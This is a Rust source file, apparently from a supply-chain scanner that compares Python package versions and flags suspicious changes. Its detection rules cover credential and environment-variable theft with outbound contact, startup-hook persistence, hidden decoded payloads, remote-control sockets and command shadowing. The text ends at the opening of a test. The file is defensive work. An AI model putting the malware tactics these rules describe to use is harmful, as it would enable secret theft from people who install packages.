use crate::facts::{Fact, Kind, CLOUD_LOGIN};
use crate::hidden::UNCLEAR;
use crate::package::{FileSummary, Summary};
use serde::Serialize;
use std::collections::{BTreeMap, HashSet};

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Level {
    Info,
    Warning,
    Danger,
}

#[derive(Debug, Serialize)]
pub struct Finding {
    pub level: Level,
    pub message: String,
    pub places: Vec<String>,
}

#[derive(Debug, Default, Serialize)]
pub struct Report {
    pub findings: Vec<Finding>,
    pub files_added: usize,
    pub files_changed: usize,
    pub files_removed: usize,
}

impl Report {
    pub fn worst(&self) -> Level {
        self.findings.iter().map(|f| f.level).max().unwrap_or(Level::Info)
    }

    fn add(&mut self, level: Level, message: impl Into<String>, places: Vec<String>) {
        self.findings.push(Finding { level, message: message.into(), places });
    }
}

struct Changed<'a> {
    path: &'a str,
    file: &'a FileSummary,
    before: Option<&'a FileSummary>,
    // counted as test code, which doesn't normally run
    test: bool,
}

impl Changed<'_> {
    fn gained(&self, kind: Kind) -> Option<&Fact> {
        let had = |f: &Fact| self.before.is_some_and(|b| b.facts.iter().any(|o| o.kind == f.kind && o.detail == f.detail));
        self.file.facts.iter().find(|f| f.kind == kind && !had(f))
    }

    fn warning(&self) -> Level {
        if self.test { Level::Info } else { Level::Warning }
    }

    fn at(&self, fact: &Fact) -> String {
        format!("{}:{}", self.path, fact.line)
    }
}

fn has(file: &FileSummary, kind: Kind) -> bool {
    file.facts.iter().any(|f| f.kind == kind)
}

fn runs_decoded_data(file: &FileSummary) -> bool {
    has(file, Kind::Decode) && (has(file, Kind::DynamicCode) || has(file, Kind::Process))
}

fn is_native(path: &str) -> bool {
    let path = path.to_ascii_lowercase();
    [".so", ".pyd", ".dll", ".dylib", ".exe"].iter().any(|ext| path.ends_with(ext)) || path.contains(".so.")
}

// import names of packages that lots of other code relies on
const WELL_KNOWN: &[&str] = &[
    "requests", "urllib3", "numpy", "pandas", "setuptools", "pkg_resources", "pip", "wheel", "six", "yaml", "certifi", "idna",
    "charset_normalizer", "chardet", "dateutil", "boto3", "botocore", "s3transfer", "typing_extensions", "packaging",
    "cryptography", "jwt", "attr", "attrs", "click", "jinja2", "markupsafe", "flask", "django", "pytz", "tzdata", "rsa",
    "pyasn1", "colorama", "tqdm", "psutil", "scipy", "pil", "cffi", "pycparser", "nacl", "paramiko", "openai", "anthropic",
    "torch", "tensorflow", "sklearn", "matplotlib", "rich", "pygments", "tomli", "platformdirs", "filelock", "virtualenv",
    "distutils", "docutils", "bs4", "lxml", "redis", "psycopg2", "pymysql", "websockets", "websocket", "starlette",
    "fastapi", "uvicorn", "werkzeug", "itsdangerous", "blinker", "zipp", "importlib_metadata", "pluggy", "pytest", "_pytest",
    "yarl", "multidict", "frozenlist", "jsonschema", "pyparsing", "wrapt", "greenlet", "sqlalchemy", "aiohttp", "httpx",
    "httpcore", "anyio", "sniffio", "h11", "pydantic", "pydantic_core", "grpc", "dotenv", "toml", "orjson", "simplejson",
    "decorator", "coverage", "mock", "docker", "git", "kubernetes",
];

const COMMON_COMMANDS: &[&str] = &[
    "git", "pip", "pipx", "python", "py", "uv", "uvx", "conda", "poetry", "sudo", "su", "ssh", "scp",
    "sftp", "gpg", "openssl", "curl", "wget", "bash", "sh", "zsh", "cmd", "powershell", "pwsh", "ls", "cd", "cat", "cp", "mv",
    "rm", "npm", "npx", "node", "yarn", "pnpm", "docker", "kubectl", "helm", "terraform", "aws", "gcloud", "az", "gh", "code",
    "claude", "cargo", "make", "brew", "apt", "apt-get", "yum", "dnf", "java", "go", "ruby", "gem", "env", "grep", "tar", "doas",
    "ssh-add", "ssh-agent", "ssh-keygen", "activate",
];

const STARTUP_MODULES: &[&str] = &["sitecustomize", "usercustomize"];
// start-up files that other packages install load these by name
const LOADED_AT_STARTUP: &[&str] = &["_virtualenv", "_distutils_hack", "pywin32_bootstrap", "apport_python_hook"];
const STARTS: &str = "New code runs every time Python starts, even if you never use this package.";

// who owns the ones that are named differently on PyPI
const OWNERS: &[(&str, &[&str])] = &[
    ("yaml", &["pyyaml"]), ("jwt", &["pyjwt"]), ("dateutil", &["python_dateutil"]), ("pil", &["pillow"]), ("sklearn", &["scikit_learn"]),
    ("bs4", &["beautifulsoup4"]), ("git", &["gitpython"]), ("dotenv", &["python_dotenv"]), ("attr", &["attrs"]),
    ("pkg_resources", &["setuptools"]), ("distutils", &["setuptools"]), ("nacl", &["pynacl"]), ("grpc", &["grpcio"]),
    ("websocket", &["websocket_client"]), ("_pytest", &["pytest"]), ("psycopg2", &["psycopg2_binary"]),
    ("tensorflow", &["tensorflow_cpu", "tensorflow_intel", "tensorflow_macos"]),
];

// the folders and modules a wheel puts next to everyone else's
fn top_level(summary: &Summary) -> HashSet<String> {
    let names = summary.files.keys().filter_map(|path| {
        let path = path.strip_prefix("data/purelib/").or_else(|| path.strip_prefix("data/platlib/")).unwrap_or(path);
        if path.starts_with("dist-info/") || path.starts_with("data/") {
            return None;
        }
        match path.split_once('/') {
            Some((folder, _)) => Some(folder),
            None => path.split_once('.').filter(|(_, kind)| *kind == "py" || kind.ends_with("so") || kind.ends_with("pyd")).map(|(name, _)| name),
        }
    });
    names.map(str::to_string).collect()
}

// pip lets one package overwrite another's files without saying so
fn other_packages(old: &Summary, new: &Summary, report: &mut Report) {
    if old.is_sdist || new.is_sdist {
        return;
    }
    let had = top_level(old);
    let fold = |name: &str| name.to_ascii_lowercase().replace(['-', '.'], "_");
    // its own name is its own to use
    let mut added: Vec<String> = top_level(new).into_iter().filter(|name| !had.contains(name) && fold(name) != fold(&new.name)).collect();
    added.retain(|name| !OWNERS.iter().any(|(module, owners)| *module == fold(name) && owners.contains(&fold(&new.name).as_str())));
    added.sort();
    let (known, other): (Vec<String>, Vec<String>) = added.into_iter().partition(|name| WELL_KNOWN.contains(&name.to_ascii_lowercase().as_str()));
    for name in known {
        report.add(Level::Warning, format!("It now installs its own {name}, which is the name of another well-known package. That can replace the real one."), vec![]);
    }
    if !other.is_empty() {
        report.add(Level::Info, format!("Also installs new top-level folders or modules: {}", other.join(", ")), vec![]);
    }
}

fn commands(old: &Summary, new: &Summary, report: &mut Report) {
    for command in new.commands.iter().filter(|c| !old.commands.contains(c)) {
        let lower = command.to_ascii_lowercase();
        let name = [".exe", ".cmd", ".bat", ".com", ".ps1", ".sh", ".fish", ".csh", ".py"].iter().find_map(|end| lower.strip_suffix(end)).unwrap_or(&lower);
        // pip3 and python3.12 are the same commands
        let name = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
        // uv may add uv
        let own = new.name == name || [("uv", "uvx"), ("awscli", "aws"), ("azure-cli", "az")].contains(&(new.name.as_str(), name));
        if COMMON_COMMANDS.contains(&name) && !own {
            report.add(Level::Warning, format!("It adds a command called {command}, which could run in place of the real one."), vec![]);
        }
    }
}

fn unless_tests(places: &[String], lenient: bool) -> Level {
    let all_tests = lenient && places.iter().all(|place| is_test(place.rsplit_once(':').map_or(place, |(path, _)| path)));
    if all_tests { Level::Info } else { Level::Warning }
}

fn is_for_ai(path: &str) -> bool {
    let path = path.to_ascii_lowercase();
    let name = path.rsplit('/').next().unwrap_or_default();
    ["agents.md", "claude.md", "gemini.md", ".cursorrules", ".windsurfrules", ".clinerules", "copilot-instructions.md", ".mcp.json"].contains(&name)
        || path.split('/').any(|folder| [".claude", ".cursor", ".codex", ".gemini", ".windsurf"].contains(&folder))
}

pub fn compare(old: &Summary, new: &Summary) -> Report {
    let mut report = Report::default();
    // a tests folder that the real code imports isn't only tests
    let lenient = !new.files.iter().any(|(path, file)| !is_test(path) && has(file, Kind::Tests));
    let test = |path: &str| lenient && is_test(path);
    let old_hashes: HashSet<(&str, bool)> = old.files.iter().map(|(p, f)| (f.hash.as_str(), test(p))).collect();
    let facts = |tests: bool| -> HashSet<(Kind, &str)> {
        old.files.iter().filter(|(p, _)| tests || !test(p)).flat_map(|(_, f)| &f.facts).map(|f| (f.kind, f.detail.as_str())).collect()
    };
    let (old_facts, old_facts_with_tests) = (facts(false), facts(true));

    let mut changed = Vec::new();
    for (path, file) in &new.files {
        let before = old.files.get(path);
        match before {
            Some(b) if b.hash == file.hash => continue,
            _ if path.contains("!/") => {}
            Some(_) => report.files_changed += 1,
            None => report.files_added += 1,
        }
        // skip files that only moved
        if !old_hashes.contains(&(file.hash.as_str(), test(path))) || runs_at_startup(path) {
            changed.push(Changed { path, file, before, test: test(path) });
        }
    }
    report.files_removed = old.files.keys().filter(|p| !new.files.contains_key(*p)).count();

    if new.ambiguous && !old.ambiguous {
        same_file_twice(&mut report);
    }
    web_links(old, new, &mut report);
    startup(old, new, &changed, &mut report);
    other_packages(old, new, &mut report);
    if old.is_sdist == new.is_sdist {
        commands(old, new, &mut report);
    }
    // sdists often carry the project's own notes, which don't get installed
    let added = if new.is_sdist { Level::Info } else { Level::Warning };
    for (is_new, level, what) in [(true, added, "now includes"), (false, Level::Info, "changed its")] {
        let files: Vec<String> = changed.iter().filter(|c| c.before.is_none() == is_new && is_for_ai(c.path)).map(|c| c.path.to_string()).collect();
        if !files.is_empty() {
            report.add(level, format!("It {what} instructions or settings for AI assistants. An AI agent that reads them may follow them."), files);
        }
    }

    let known = |c: &Changed| if c.test { &old_facts_with_tests } else { &old_facts };
    let mut gained: BTreeMap<(Kind, &str), Vec<String>> = BTreeMap::new();
    for c in &changed {
        for f in c.file.facts.iter().filter(|f| !known(c).contains(&(f.kind, f.detail.as_str()))) {
            gained.entry((f.kind, f.detail.as_str())).or_default().push(c.at(f));
        }
    }
    hidden(old, new, &changed, lenient, &mut report);
    for ((kind, detail), places) in &gained {
        match kind {
            Kind::Secret => report.add(
                if *detail == CLOUD_LOGIN { Level::Warning } else { Level::Danger },
                format!("New code refers to {detail}. The old version didn't."),
                places.clone(),
            ),
            Kind::Persistence => report.add(
                Level::Warning,
                format!("New code refers to a place that makes programs start by themselves ({detail})."),
                places.clone(),
            ),
            Kind::HiddenText => report.add(
                Level::Danger,
                format!("New code uses {detail}, which can make it look different from what it does."),
                places.clone(),
            ),
            Kind::Spy => report.add(unless_tests(places, lenient), format!("New code can {detail}. The old version couldn't."), places.clone()),
            Kind::Agent => report.add(
                unless_tests(places, lenient),
                format!("New code refers to an AI assistant's settings or instructions ({detail})."),
                places.clone(),
            ),
            Kind::Archive => report.add(
                unless_tests(places, lenient),
                "New code loads more code from inside an archive, which this tool may not be able to see into.",
                places.clone(),
            ),
            Kind::Background => report.add(
                Level::Warning,
                "New code can start programs that keep running hidden in the background.",
                places.clone(),
            ),
            _ => {}
        }
    }

    let old_ran_decoded = old.files.values().any(runs_decoded_data);
    let mut memory: BTreeMap<(Level, String), Vec<String>> = BTreeMap::new();
    for c in &changed {
        if c.path == "setup.py" {
            install_script(c, &mut report);
        }
        on_import(c, &mut report);
        let names: Vec<&Fact> = c.file.facts.iter().filter(|f| f.kind == Kind::Memory && !known(c).contains(&(f.kind, f.detail.as_str()))).collect();
        // one name is common in low-level tools, but it takes two to load something and run it
        let found = match names[..] {
            [] => None,
            [one] if one.detail == "CreateThread" => None,
            [one] => {
                let harmless = one.detail == "memfd_create" && !has(c.file, Kind::Process) && !has(c.file, Kind::Native);
                Some((if harmless { Level::Info } else { c.warning() }, format!("New code mentions a low-level memory function ({}).", one.detail)))
            }
            _ => Some((
                if c.test { Level::Warning } else { Level::Danger },
                "New code can put machine code straight into memory and run it, which hides what it does.".to_string(),
            )),
        };
        if let Some(key) = found {
            memory.entry(key).or_default().push(c.at(names[0]));
        }
        if !runs_decoded_data(c.file) || c.before.is_some_and(runs_decoded_data) {
            continue;
        }
        let places: Vec<String> = [Kind::Blob, Kind::Decode, Kind::DynamicCode, Kind::Process].iter()
            .filter_map(|k| c.file.facts.iter().find(|f| f.kind == *k)).map(|f| c.at(f)).collect();
        if c.gained(Kind::Blob).is_some() {
            report.add(Level::Danger, "New code unpacks a hidden block of data and can run it. Malware often does this.", places);
        } else if !old_ran_decoded {
            report.add(c.warning(), "The same file can now decode data and run code or programs.", places);
        }
    }
    for ((level, message), places) in memory {
        report.add(level, message, places);
    }
    // the same thing split over two files
    let old_has = |kind: Kind| old.files.values().any(|f| has(f, kind));
    let gains = |kind: Kind| changed.iter().filter(|c| !c.test).find_map(|c| c.file.facts.iter().find(|f| f.kind == kind).map(|f| c.at(f)));
    if !old_has(Kind::Decode) && !old_has(Kind::DynamicCode) && !changed.iter().any(|c| runs_decoded_data(c.file)) {
        if let (Some(decodes), Some(runs)) = (gains(Kind::Decode), gains(Kind::DynamicCode)) {
            report.add(Level::Warning, "It can now decode data and run code. The old version did neither.", vec![decodes, runs]);
        }
    }

    let abilities = [
        (Kind::Process, "start other programs on your computer"),
        (Kind::Network, "use the internet"),
        (Kind::Native, "load compiled programs directly, which this tool can't see inside"),
    ];
    for (kind, ability) in abilities {
        let could = |tests: bool| old.files.iter().any(|(p, f)| has(f, kind) && test(p) == tests);
        let places = |tests: bool| -> Vec<String> {
            changed.iter().filter(|c| c.test == tests)
                .filter_map(|c| c.file.facts.iter().find(|f| f.kind == kind).map(|f| c.at(f))).collect()
        };
        if could(false) {
            continue;
        }
        if !places(false).is_empty() {
            report.add(Level::Warning, format!("It can now {ability}. The old version couldn't."), places(false));
        } else if !could(true) && !places(true).is_empty() {
            report.add(Level::Info, format!("Its test files can now {ability}. They don't normally run."), places(true));
        }
    }
    let sends_environment = |f: &FileSummary| has(f, Kind::EnvDump) && has(f, Kind::Network);
    for c in changed.iter().filter(|c| sends_environment(c.file) && !c.before.is_some_and(sends_environment)) {
        if let Some(f) = c.file.facts.iter().find(|f| f.kind == Kind::EnvDump) {
            report.add(
                c.warning(),
                "The same file can now read all your environment variables (often passwords and keys) and use the internet.",
                vec![c.at(f)],
            );
        }
    }

    // test files get a lower level here but aren't skipped, because the real code may load them in a way that can't be seen
    let serious = |c: &Changed| if c.test { Level::Warning } else { Level::Danger };
    let new_hosts = |c: &Changed| c.file.facts.iter().any(|f| f.kind == Kind::Host && !known(c).contains(&(f.kind, f.detail.as_str())));
    let fetches_and_runs = |f: &FileSummary| has(f, Kind::Process) && has(f, Kind::Network);
    for c in changed.iter().filter(|c| has(c.file, Kind::Network) && new_hosts(c)) {
        // programs often copy these settings to start another program, which is only worth a closer look
        if let Some(f) = c.gained(Kind::EnvDump).filter(|_| !has(c.file, Kind::Process)) {
            report.add(serious(c), "New code reads all your environment variables (often passwords and keys) and contacts a new web address.", vec![c.at(f)]);
        } else if let Some(f) = c.gained(Kind::Token) {
            report.add(c.warning(), format!("New code reads a private setting ({}) and contacts a new web address.", f.detail), vec![c.at(f)]);
        }
        // the usual shape of a downloader, even when the package could already do both somewhere else
        if fetches_and_runs(c.file) && !c.before.is_some_and(fetches_and_runs) && !c.path.ends_with("__init__.py") {
            let places = [Kind::Network, Kind::Process].iter().filter_map(|k| c.file.facts.iter().find(|f| f.kind == *k)).map(|f| c.at(f)).collect();
            report.add(c.warning(), "One file can now both use the internet and start programs, and it mentions a new web address.", places);
        }
    }
    let gives_control = |f: &FileSummary| has(f, Kind::Control) && f.facts.iter().any(|f| f.kind == Kind::Network && f.detail == "socket");
    for c in changed.iter().filter(|c| gives_control(c.file) && !c.before.is_some_and(gives_control)) {
        report.add(serious(c), "New code can let someone else control your computer over the internet.", c.file.facts.iter().filter(|f| f.kind == Kind::Control).map(|f| c.at(f)).collect());
    }
    hosts(&gained, &mut report);
    unreadable(old, &changed, &mut report);

    let dependencies = new_dependencies(old, new);
    if !dependencies.is_empty() {
        report.add(Level::Info, format!("Also installs new packages: {}", dependencies.join(", ")), vec![]);
    }
    report
}

// for packages with no earlier version. All of it is new, so this keeps only what ordinary packages hardly ever do
pub fn alone(new: &Summary) -> Report {
    let nothing = Summary { is_sdist: new.is_sdist, name: new.name.clone(), ..Summary::default() };
    let mut report = compare(&nothing, new);
    report.findings.retain(|f| UNUSUAL.iter().any(|start| f.message.starts_with(start)));
    for f in &mut report.findings {
        for (from, to) in [("New code ", "Its code "), ("can now", "can"), ("It now ", "It "), (" The old version didn't.", "")] {
            f.message = f.message.replace(from, to);
        }
        // some good packages need this, and there's no older version to show if it's normal here
        if f.message == STARTS.replace("New code ", "Its code ") {
            f.level = Level::Warning;
        }
        // with no older version, these alone don't say much
        let is_odd = ["text-direction", "look-alike", "unusual text encoding"].iter().any(|what| f.message.contains(what));
        let offline = f.message.starts_with("Code that runs when you import it") && {
            let path = f.places.first().and_then(|p| p.rsplit_once(':')).map_or("", |(path, _)| path);
            !new.files.get(path).is_some_and(|file| has(file, Kind::Network))
        };
        if is_odd || offline {
            f.level = Level::Warning;
        }
        // about 1 in 700 good packages do this, but it's the most common way for bad ones to start
        if f.message.starts_with("The install script") {
            f.level = Level::Danger;
        }
    }
    report
}

const UNUSUAL: &[&str] = &[
    "New code unpacks", "New code downloads", "New code runs", "New code spells", "New code starts a", "New code comes with",
    "New code hides", "New code can put", "New code can let", "New code reads all", "New code uses ", "Some files couldn't", "New code refers to your browser",
    "New code refers to your crypto", "Code that runs when you import it can now go online", "The install script can now go online",
    "The install script can now use the internet",
    "The download lists", "Installing it downloads", "It adds a command", "It now installs its own", "It makes Python look",
    "It hides a program", "A file that runs",
];
const DISGUISED: &str = "It hides a program or code behind a file that claims to be something else.";

fn same_file_twice(report: &mut Report) {
    report.add(Level::Danger, "The download lists a file in two different ways, which can hide what really gets installed.", vec![]);
}

fn web_links(old: &Summary, new: &Summary, report: &mut Report) {
    for link in new.links.iter().filter(|l| !old.links.contains(l)) {
        report.add(Level::Danger, format!("Installing it downloads a file from a web link that can't be checked: {link}"), vec![]);
    }
}

pub fn new_dependencies(old: &Summary, new: &Summary) -> Vec<String> {
    new.requires.iter().filter(|r| !old.requires.contains(r)).cloned().collect()
}

fn is_test(path: &str) -> bool {
    let path = path.to_ascii_lowercase();
    let (folders, file) = path.rsplit_once('/').unwrap_or(("", &path));
    folders.split('/').any(|f| ["test", "tests", "selftest"].contains(&f)) || file == "conftest.py"
}

fn runs_at_startup(path: &str) -> bool {
    path.ends_with(".pth") || path.ends_with(".start") || startup_module(path).is_some_and(|m| STARTUP_MODULES.contains(&m) || LOADED_AT_STARTUP.contains(&m))
}

// the name Python would import a top-level file or folder by
fn startup_module(path: &str) -> Option<&str> {
    let path = path.strip_prefix("data/purelib/").or_else(|| path.strip_prefix("data/platlib/")).unwrap_or(path);
    // .data/data can put a file anywhere, so there only the last part counts
    let path = match path.strip_prefix("data/data/") {
        Some(inside) => inside.rfind("/sitecustomize").or(inside.rfind("/usercustomize")).map_or(inside, |at| &inside[at + 1..]),
        None => path,
    };
    let (name, rest) = path.split_once(['.', '/'])?;
    let loads = if path[name.len()..].starts_with('/') {
        rest.starts_with("__init__.")
    } else {
        ["py", "pyc", "pyw"].contains(&rest) || rest.ends_with("so") || rest.ends_with("pyd")
    };
    loads.then_some(name)
}

fn is_customize(path: &str) -> bool {
    startup_module(path).is_some_and(|module| STARTUP_MODULES.contains(&module))
}

// Python's packaging tool writes these exact lines for packages that share a folder name
fn is_shared_folder_line(line: &str, new: &Summary) -> bool {
    let Some(quoted) = line.split_once("*('").and_then(|(_, l)| l.split_once(')')).map(|(l, _)| l) else { return false };
    let parts: Vec<&str> = quoted.split(',').map(|p| p.trim().trim_matches('\'')).filter(|p| !p.is_empty()).collect();
    if parts.is_empty() || !parts.iter().all(|p| p.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')) {
        return false;
    }
    let (name, last) = (parts.join("."), parts[parts.len() - 1]);
    let list = if let [one] = parts[..] { format!("'{one}',") } else { format!("'{}'", parts.join("', '")) };
    let folder = format!("p = os.path.join(sys._getframe(1).f_locals['sitedir'], *({list}))");
    let end = "mp = (m or []) and m.__dict__.setdefault('__path__',[])";
    let find = format!("sys.modules.setdefault('{name}', importlib.util.module_from_spec(importlib.machinery.PathFinder.find_spec('{name}', [os.path.dirname(p)])));m = m or sys.modules.setdefault('{name}', types.ModuleType('{name}'))");
    let known = [
        format!("import sys,types,os; {folder}; ie = os.path.exists(os.path.join(p,'__init__.py')); m = not ie and sys.modules.setdefault('{name}',types.ModuleType('{name}')); {end}; (p not in mp) and mp.append(p)"),
        format!("import sys, types, os;{folder};ie = os.path.exists(os.path.join(p,'__init__.py'));m = not ie and sys.modules.setdefault('{name}', types.ModuleType('{name}'));{end};(p not in mp) and mp.append(p)"),
        format!("import sys, types, os;has_mfs = sys.version_info > (3, 5);{folder};importlib = has_mfs and __import__('importlib.util');has_mfs and __import__('importlib.machinery');m = has_mfs and {find};{end};(p not in mp) and mp.append(p)"),
        format!("import sys, types, os;{folder};importlib = __import__('importlib.util');__import__('importlib.machinery');m = {find};{end};(p not in mp) and mp.append(p)"),
    ];
    let inner = if parts.len() > 1 { format!("m and setattr(sys.modules['{}'], '{last}', m)", parts[..parts.len() - 1].join(".")) } else { String::new() };
    let matches = known.iter().any(|k| {
        line.strip_prefix(k.as_str()).is_some_and(|rest| if inner.is_empty() { rest.is_empty() } else { rest.trim_start_matches([';', ' ']) == inner })
    });
    // a compiled file with the folder's name would run too
    let path = parts.join("/").to_ascii_lowercase();
    let loads_compiled = new.files.keys().map(|f| f.to_ascii_lowercase()).filter(|f| f.ends_with(".so") || f.ends_with(".pyd")).any(|f| {
        let f = f.trim_start_matches("data/purelib/").trim_start_matches("data/platlib/");
        [format!("{path}."), format!("{path}/__init__.")].iter().any(|start| f.starts_with(start.as_str()))
    });
    matches && !loads_compiled
}

// Checked file by file, so an old harmless use somewhere else can't cover for a new one.
fn hidden(old: &Summary, new: &Summary, changed: &[Changed], lenient: bool, report: &mut Report) {
    let is_test = |path: &str| lenient && is_test(path);
    fn details(file: &FileSummary) -> impl Iterator<Item = &str> {
        file.facts.iter().filter(|f| f.kind == Kind::Hidden).map(|f| f.detail.as_str())
    }
    let message = |detail: &'_ str| detail.split('#').next().unwrap_or_default().to_string();
    // gone from an old file, so it probably only moved
    let mut moved: HashSet<(&str, bool)> = HashSet::new();
    for (path, file) in &old.files {
        let still: HashSet<&str> = new.files.get(path).into_iter().flat_map(details).collect();
        moved.extend(details(file).filter(|d| !still.contains(d)).map(|d| (d, is_test(path))));
    }
    let mut found: BTreeMap<String, (Level, Vec<String>)> = BTreeMap::new();
    for c in changed {
        let before: HashSet<&str> = c.before.into_iter().flat_map(details).collect();
        let messages: HashSet<String> = before.iter().map(|d| message(d)).collect();
        for f in c.file.facts.iter().filter(|f| f.kind == Kind::Hidden) {
            let detail = f.detail.as_str();
            if before.contains(detail) || moved.contains(&(detail, false)) || (c.test && moved.contains(&(detail, true))) {
                continue;
            }
            let message = message(detail);
            let level = if c.test || messages.contains(&message) || message == UNCLEAR { Level::Warning } else { Level::Danger };
            let entry = found.entry(message).or_insert((level, Vec::new()));
            entry.0 = entry.0.max(level);
            entry.1.push(c.at(f));
        }
    }
    for (message, (level, places)) in found {
        report.add(level, message, places);
    }
}

fn startup(old: &Summary, new: &Summary, changed: &[Changed], report: &mut Report) {
    let old_lines: HashSet<&String> = old.files.values().flat_map(|f| f.startup_lines.iter().chain(&f.paths)).collect();
    let runs_by_itself = |module: &str| STARTUP_MODULES.contains(&module) || LOADED_AT_STARTUP.contains(&module);
    for c in changed {
        let new_lines = c.file.startup_lines.iter().any(|l| !old_lines.contains(l) && !is_shared_folder_line(l, new));
        let loaded = !new.is_sdist && c.before.is_none() && startup_module(c.path).is_some_and(|m| LOADED_AT_STARTUP.contains(&m));
        if new_lines || is_customize(c.path) || loaded {
            report.add(Level::Danger, STARTS, vec![c.path.to_string()]);
        }
        // Python only reads the ones directly in its package folder. AI models are often called .pth too
        let place = c.path.strip_prefix("data/purelib/").or_else(|| c.path.strip_prefix("data/platlib/")).unwrap_or(c.path);
        let nested = place.contains('/');
        let is_text = !c.file.paths.iter().any(|l| l.contains(|c: char| c.is_control() || c == '\u{fffd}'));
        let lines = c.file.paths.iter().filter(|l| !old_lines.contains(l) && (!nested || (new.is_sdist && is_text)));
        let worst = lines.map(|line| {
            let folder = line.replace('\\', "/");
            let folder = folder.trim_start_matches("./").trim_end_matches('/');
            let lower = folder.to_ascii_lowercase();
            let outside = folder.starts_with('/') || folder.contains(':') || folder.split('/').any(|part| part == "..");
            let unseen = outside || [".zip", ".egg", ".whl", ".pyz"].iter().any(|end| lower.ends_with(end));
            let starts = new.files.keys().any(|path| {
                let path = path.strip_prefix("data/purelib/").or_else(|| path.strip_prefix("data/platlib/")).unwrap_or(path);
                path.strip_prefix(folder).and_then(|rest| rest.strip_prefix('/')).and_then(startup_module).is_some_and(runs_by_itself)
            });
            let (level, message) = if starts {
                (Level::Danger, STARTS.to_string())
            } else if unseen {
                (Level::Danger, format!("It makes Python look for code in {line} every time it starts, and this tool can't see what's there."))
            } else {
                (Level::Warning, format!("It makes Python look for code in one more folder every time it starts ({line})."))
            };
            (level, message)
        }).max_by_key(|(level, _)| *level);
        if let Some((level, message)) = worst {
            report.add(level, message, vec![c.path.to_string()]);
        }
    }
}

fn on_import(c: &Changed, report: &mut Report) {
    if !c.path.ends_with("__init__.py") {
        return;
    }
    let online_and_runs = |f: &FileSummary| has(f, Kind::Process) && (has(f, Kind::Network) || has(f, Kind::Host));
    let places = || -> Vec<String> {
        [Kind::Process, Kind::Network, Kind::Host].iter()
            .filter_map(|k| c.file.facts.iter().find(|f| f.kind == *k)).map(|f| c.at(f)).collect()
    };
    if online_and_runs(c.file) && !c.before.is_some_and(online_and_runs) {
        report.add(if c.test { Level::Warning } else { Level::Danger }, "Code that runs when you import it can now go online and start programs.", places());
    } else if has(c.file, Kind::Process) && !c.before.is_some_and(|b| has(b, Kind::Process)) {
        report.add(c.warning(), "Code that runs when you import it can now start other programs.", places());
    }
}

fn install_script(c: &Changed, report: &mut Report) {
    for (kind, what) in [(Kind::Process, "start other programs"), (Kind::Network, "use the internet"), (Kind::DynamicCode, "run hidden code")] {
        if let (Some(f), false) = (c.gained(kind), c.before.is_some_and(|b| has(b, kind))) {
            report.add(Level::Warning, format!("The install script can now {what}."), vec![c.at(f)]);
        }
    }
    if has(c.file, Kind::Process) && has(c.file, Kind::Network) && !c.before.is_some_and(|b| has(b, Kind::Process) || has(b, Kind::Network)) {
        report.add(Level::Danger, "The install script can now go online and start programs.", vec![c.path.to_string()]);
    }
}

fn hosts(gained: &BTreeMap<(Kind, &str), Vec<String>>, report: &mut Report) {
    let (mut names, mut places) = (Vec::new(), Vec::new());
    for ((_, host), at) in gained.iter().filter(|((k, _), _)| *k == Kind::Host) {
        if host.parse::<std::net::Ipv4Addr>().is_ok() {
            report.add(Level::Warning, format!("New code mentions a raw internet address with no name: {host}"), at.clone());
        } else {
            names.push(*host);
            places.extend(at.iter().cloned());
        }
    }
    if !names.is_empty() {
        report.add(Level::Info, format!("Mentions new web addresses: {}", names.join(", ")), places);
    }
}

fn unreadable(old: &Summary, changed: &[Changed], report: &mut Report) {
    let paths = |test: &dyn Fn(&Changed) -> bool| -> Vec<String> {
        changed.iter().filter(|c| test(c)).map(|c| c.path.to_string()).collect()
    };
    let native = paths(&|c| is_native(c.path) || c.file.program);
    if !native.is_empty() {
        let first_time = !old.files.iter().any(|(path, file)| is_native(path) || file.program);
        let (level, message) = if first_time {
            (Level::Warning, "It now includes compiled programs. The old version had none, and this tool can't see inside them.")
        } else {
            (Level::Info, "Compiled files changed. This tool can't see inside them.")
        };
        report.add(level, message, native);
    }
    let disguised = paths(&|c| c.file.disguised);
    if !disguised.is_empty() {
        report.add(Level::Danger, DISGUISED, disguised);
    }
    let bytecode = paths(&|c| c.path.ends_with(".pyc"));
    if !bytecode.is_empty() {
        let level = if old.files.keys().any(|p| p.ends_with(".pyc")) { Level::Warning } else { Level::Danger };
        report.add(level, "It includes compiled Python, which can do something different from the code you can read.", bytecode);
    }
    let unread_startup = paths(&|c| c.file.unread && runs_at_startup(c.path));
    if !unread_startup.is_empty() {
        report.add(Level::Danger, "A file that runs every time Python starts is too large to check.", unread_startup);
    }
    let is_code = |c: &Changed| [".py", ".pyw", ".pyx", ".zip", ".whl", ".egg", ".pyz"].iter().any(|end| c.path.to_ascii_lowercase().ends_with(end));
    let unread = |code: bool| paths(&|c| c.file.unread && !runs_at_startup(c.path) && (is_code(c) && !c.test) == code);
    if !unread(true).is_empty() {
        report.add(Level::Warning, "Some files couldn't be checked, because they're too large or locked.", unread(true));
    }
    if !unread(false).is_empty() {
        report.add(Level::Info, "Some data files are too large to check.", unread(false));
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::facts::analyze;

    fn package(files: &[(&str, &str)]) -> Summary {
        let mut s = Summary::default();
        for (path, text) in files {
            let startup_lines = if path.ends_with(".pth") { vec![text.to_string()] } else { vec![] };
            let file = FileSummary { hash: text.to_string(), facts: analyze(text), startup_lines, ..FileSummary::default() };
            s.files.insert(path.to_string(), file);
        }
        s
    }

    fn worst(old: &[(&str, &str)], new: &[(&str, &str)]) -> Level {
        compare(&package(old), &package(new)).worst()
    }

    const PLAIN: (&str, &str) = ("a/core.py", "def add(a, b):\n    return a + b\n");

    #[test]
    fn ordinary_updates_stay_quiet() {
        assert_eq!(worst(&[PLAIN], &[PLAIN]), Level::Info);
        assert_eq!(worst(&[PLAIN], &[("a/core.py", "def add(a, b, c=0):\n    return a + b + c\n")]), Level::Info);
        let web = ("a/web.py", "import requests\nrequests.get('https://api.one.invalid')");
        let web2 = ("a/web.py", "import requests\nrequests.get('https://api.two.invalid')");
        assert_eq!(worst(&[web], &[web2]), Level::Info);
        let ssh = "p = '~/.ssh/config'";
        assert_eq!(worst(&[("a/x.py", ssh)], &[("a/y.py", ssh)]), Level::Info);
    }

    #[test]
    fn catches_payload_added_to_an_existing_file() {
